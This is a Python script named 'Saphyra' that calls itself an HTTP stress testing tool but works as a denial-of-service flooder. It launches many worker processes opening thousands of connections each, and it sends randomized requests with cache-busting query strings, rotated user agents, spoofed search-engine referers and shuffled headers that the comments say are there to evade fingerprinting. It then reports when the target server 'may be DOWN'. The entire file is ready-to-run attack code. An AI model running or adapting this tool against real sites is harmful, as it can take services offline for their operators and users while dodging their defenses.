#!/usr/bin/env python3
"""
Saphyra - HTTP stress testing tool.

Usage: python saphyra.py <url> [options]

Options:
  -h, --help        Show this help message
  -d, --debug       Enable debug output
  -w, --workers     Number of concurrent workers (default: 50)
  -s, --sockets     Number of sockets per worker (default: 4000)
  -m, --method      HTTP method: get, post, random (default: get)
  -u, --useragents  Path to a file with user agents (one per line)
"""

from multiprocessing import Process, Manager
from urllib.parse import urlparse
import sys
import getopt
import random
import time
import os
import http.client

HTTPCLIENT = http.client

DEBUG = False

METHOD_GET = "get"
METHOD_POST = "post"
METHOD_RAND = "random"

JOIN_TIMEOUT = 1.0

DEFAULT_WORKERS = 50
DEFAULT_SOCKETS = 4000

# Base path relative to this file so tests and external callers work correctly
_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
_UA_FILE = os.path.join(_BASE_DIR, "lists", "useragents.txt")

with open(_UA_FILE) as _f:
    USER_AGENTS = [line.strip() for line in _f if line.strip()]


class Saphyra:
    """Orchestrates multiple Striker workers against a target URL."""

    def __init__(self, url: str) -> None:
        self.url = url
        self.manager = Manager()
        self.counter = self.manager.list([0, 0])
        self.last_counter = [0, 0]
        self.workersQueue: list = []
        self.useragents: list = []
        self.nr_workers: int = DEFAULT_WORKERS
        self.nr_sockets: int = DEFAULT_SOCKETS
        self.method: str = METHOD_GET

    def exit(self) -> None:
        self.stats()
        print("Shutting down Saphyra")

    def __del__(self) -> None:
        try:
            self.exit()
        except Exception:
            pass

    def printHeader(self) -> None:
        print()
        print()

    def fire(self) -> None:
        """Start all workers and monitor until complete."""
        self.printHeader()
        print(
            f"MODE: '{self.method}' - WORKERS: {self.nr_workers}"
            f"  - CONNECTIONS: {self.nr_sockets} "
        )

        if DEBUG:
            print(f"Starting {self.nr_workers} concurrent workers")

        for i in range(int(self.nr_workers)):
            try:
                worker = Striker(self.url, self.nr_sockets, self.counter)
                worker.useragents = self.useragents
                worker.method = self.method
                self.workersQueue.append(worker)
                worker.start()
            except Exception:
                error(f"Failed to start worker {i}")

        if DEBUG:
            print("Initiating monitor")
        self.monitor()

    def stats(self) -> None:
        """Print current success/failure counters."""
        try:
            if self.counter[0] > 0 or self.counter[1] > 0:
                print(
                    f"{self.counter[0]} Saphyra strikes deferred."
                    f" ({self.counter[1]} Failed)"
                )

                if (
                    self.counter[0] > 0
                    and self.counter[1] > 0
                    and self.last_counter[0] == self.counter[0]
                    and self.counter[1] > self.last_counter[1]
                ):
                    print("\tServer may be DOWN!")

                self.last_counter[0] = self.counter[0]
                self.last_counter[1] = self.counter[1]
        except Exception:
            pass  # silently ignore

    def monitor(self) -> None:
        """Block until all workers have finished."""
        while len(self.workersQueue) > 0:
            try:
                for worker in self.workersQueue:
                    if worker is not None and worker.is_alive():
                        worker.join(JOIN_TIMEOUT)
                    else:
                        self.workersQueue.remove(worker)

                self.stats()

            except (KeyboardInterrupt, SystemExit):
                print("CTRL+C received. Killing all workers")
                for worker in self.workersQueue:
                    try:
                        if DEBUG:
                            print(f"Killing worker {worker.name}")
                        worker.stop()
                    except Exception:
                        pass  # silently ignore
                if DEBUG:
                    raise
                else:
                    pass


class Striker(Process):
    """A single worker process that hammers the target with HTTP requests."""

    def __init__(self, url: str, nr_sockets: int, counter) -> None:
        super().__init__()

        self.counter = counter
        self.nr_socks = nr_sockets
        self.socks: list = []
        self.runnable = True
        self.method = METHOD_GET
        self.useragents: list = []

        parsed = urlparse(url)

        self.ssl = parsed.scheme == "https"
        self.host = parsed.netloc.split(":")[0]
        self.url = parsed.path or "/"
        self.port = parsed.port or (443 if self.ssl else 80)

        self.referers = [
            "http://www.google.com/",
            "http://www.bing.com/",
            "http://www.baidu.com/",
            "http://www.yandex.com/",
            f"http://{self.host}/",
        ]

    def __del__(self) -> None:
        self.stop()

    def buildblock(self, size: int) -> str:
        """Build a random alphanumeric string of the given length."""
        _LOWERCASE = range(97, 123)
        _UPPERCASE = range(65, 91)
        _NUMERIC = range(48, 58)

        valid_chars = list(_LOWERCASE) + list(_UPPERCASE) + list(_NUMERIC)
        return "".join(chr(random.choice(valid_chars)) for _ in range(size))

    def run(self) -> None:
        if DEBUG:
            print(f"Starting worker {self.name}")

        while self.runnable:
            try:
                for _ in range(self.nr_socks):
                    if self.ssl:
                        conn = HTTPCLIENT.HTTPSConnection(self.host, self.port)
                    else:
                        conn = HTTPCLIENT.HTTPConnection(self.host, self.port)
                    self.socks.append(conn)

                for conn_req in self.socks:
                    req_url, headers = self.createPayload()
                    method = (
                        random.choice([METHOD_GET, METHOD_POST])
                        if self.method == METHOD_RAND
                        else self.method
                    )
                    conn_req.request(method.upper(), req_url, None, headers)

                for conn_resp in self.socks:
                    conn_resp.getresponse()
                    self.incCounter()

                self.closeConnections()

            except Exception:
                self.incFailed()
                if DEBUG:
                    raise
                else:
                    pass  # silently ignore

        if DEBUG:
            print(f"Worker {self.name} completed run. Sleeping...")

    def closeConnections(self) -> None:
        for conn in self.socks:
            try:
                conn.close()
            except Exception:
                pass  # silently ignore
        self.socks.clear()

    def createPayload(self) -> tuple:
        req_url, headers = self.generateData()

        random_keys = list(headers.keys())
        random.shuffle(random_keys)
        random_headers = {k: headers[k] for k in random_keys}

        return req_url, random_headers

    def generateQueryString(self, amount: int = 1) -> str:
        """Return a URL-encoded query string with *amount* random key=value pairs."""
        parts = [
            f"{self.buildblock(random.randint(3, 10))}={self.buildblock(random.randint(3, 20))}"
            for _ in range(amount)
        ]
        return "&".join(parts)

    def generateData(self) -> tuple:
        param_joiner = "&" if "?" in self.url else "?"
        request_url = self.generateRequestUrl(param_joiner)
        http_headers = self.generateRandomHeaders()
        return request_url, http_headers

    def generateRequestUrl(self, param_joiner: str = "?") -> str:
        return self.url + param_joiner + self.generateQueryString(random.randint(1, 5))

    def getUserAgent(self) -> str:
        """Return a user agent string — from the custom list or the bundled UA file."""
        if self.useragents:
            return random.choice(self.useragents)
        return random.choice(USER_AGENTS)

    def generateRandomHeaders(self) -> dict:
        """Build a randomised set of HTTP headers to avoid fingerprinting."""
        no_cache_directives = ["no-cache", "max-age=0"]
        random.shuffle(no_cache_directives)
        nr_no_cache = random.randint(1, len(no_cache_directives) - 1)
        no_cache = ", ".join(no_cache_directives[:nr_no_cache])

        accept_encoding = ["''", "*", "identity", "gzip", "deflate"]
        random.shuffle(accept_encoding)
        nr_encodings = random.randint(1, max(1, len(accept_encoding) // 2))
        round_encodings = accept_encoding[:nr_encodings]

        http_headers: dict = {
            "User-Agent": self.getUserAgent(),
            "Cache-Control": no_cache,
            "Accept-Encoding": ", ".join(round_encodings),
            "Connection": "keep-alive",
            "Keep-Alive": str(random.randint(1, 1000)),
            "Host": self.host,
        }

        # Randomly-added headers to make fingerprinting harder
        if random.randrange(2) == 0:
            accept_charset = [
                "ISO-8859-1",
                "utf-8",
                "Windows-1251",
                "ISO-8859-2",
                "ISO-8859-15",
            ]
            random.shuffle(accept_charset)
            http_headers["Accept-Charset"] = (
                f"{accept_charset[0]},{accept_charset[1]}"
                f";q={round(random.random(), 1)},*;q={round(random.random(), 1)}"
            )

        if random.randrange(2) == 0:
            url_part = self.buildblock(random.randint(5, 10))
            random_referer = random.choice(self.referers) + url_part
            if random.randrange(2) == 0:
                random_referer += "?" + self.generateQueryString(random.randint(1, 10))
            http_headers["Referer"] = random_referer

        if random.randrange(2) == 0:
            http_headers["Content-Type"] = random.choice(
                ["multipart/form-data", "application/x-url-encoded"]
            )

        if random.randrange(2) == 0:
            http_headers["Cookie"] = self.generateQueryString(random.randint(1, 5))

        return http_headers

    def stop(self) -> None:
        self.runnable = False
        self.closeConnections()
        try:
            self.terminate()
        except Exception:
            pass

    def incCounter(self) -> None:
        try:
            self.counter[0] += 1
        except Exception:
            pass

    def incFailed(self) -> None:
        try:
            self.counter[1] += 1
        except Exception:
            pass


def usage() -> None:
    print("Usage: saphyra.py <url> [options]")
    print("Example: python saphyra.py http://example.com/")
    print()
    print("Options:")
    print("  -h, --help        Show this help")
    print("  -d, --debug       Enable debug output")
    print("  -w, --workers     Number of workers (default: 50)")
    print("  -s, --sockets     Sockets per worker (default: 4000)")
    print("  -m, --method      HTTP method: get, post, random (default: get)")
    print("  -u, --useragents  Path to custom user-agent list")


def error(msg: str) -> None:
    sys.stderr.write(msg + "\n")
    usage()
    sys.exit(2)


def main() -> None:
    if len(sys.argv) < 2:
        error("Please supply at least the URL")

    url = sys.argv[1]

    if url in ("-h", "--help"):
        usage()
        sys.exit()

    if not url.lower().startswith("http"):
        error("Invalid URL supplied")

    try:
        opts, _args = getopt.getopt(
            sys.argv[2:],
            "dhw:s:m:u:",
            ["debug", "help", "workers=", "sockets=", "method=", "useragents="],
        )
    except getopt.GetoptError as err:
        sys.stderr.write(str(err) + "\n")
        usage()
        sys.exit(2)

    workers = DEFAULT_WORKERS
    socks = DEFAULT_SOCKETS
    method = METHOD_GET
    useragents: list = []

    for o, a in opts:
        if o in ("-h", "--help"):
            usage()
            sys.exit()
        elif o in ("-u", "--useragents"):
            try:
                with open(a) as f:
                    useragents = [line.strip() for line in f if line.strip()]
            except OSError:
                error(f"Cannot read file {a}")
        elif o in ("-s", "--sockets"):
            socks = int(a)
        elif o in ("-w", "--workers"):
            workers = int(a)
        elif o in ("-d", "--debug"):
            global DEBUG
            DEBUG = True
        elif o in ("-m", "--method"):
            if a in (METHOD_GET, METHOD_POST, METHOD_RAND):
                method = a
            else:
                error(f"Method '{a}' is invalid")
        else:
            error(f"Option '{o}' doesn't exist")

    saphyra = Saphyra(url)
    saphyra.useragents = useragents
    saphyra.nr_workers = workers
    saphyra.method = method
    saphyra.nr_sockets = socks
    saphyra.fire()


if __name__ == "__main__":
    main()
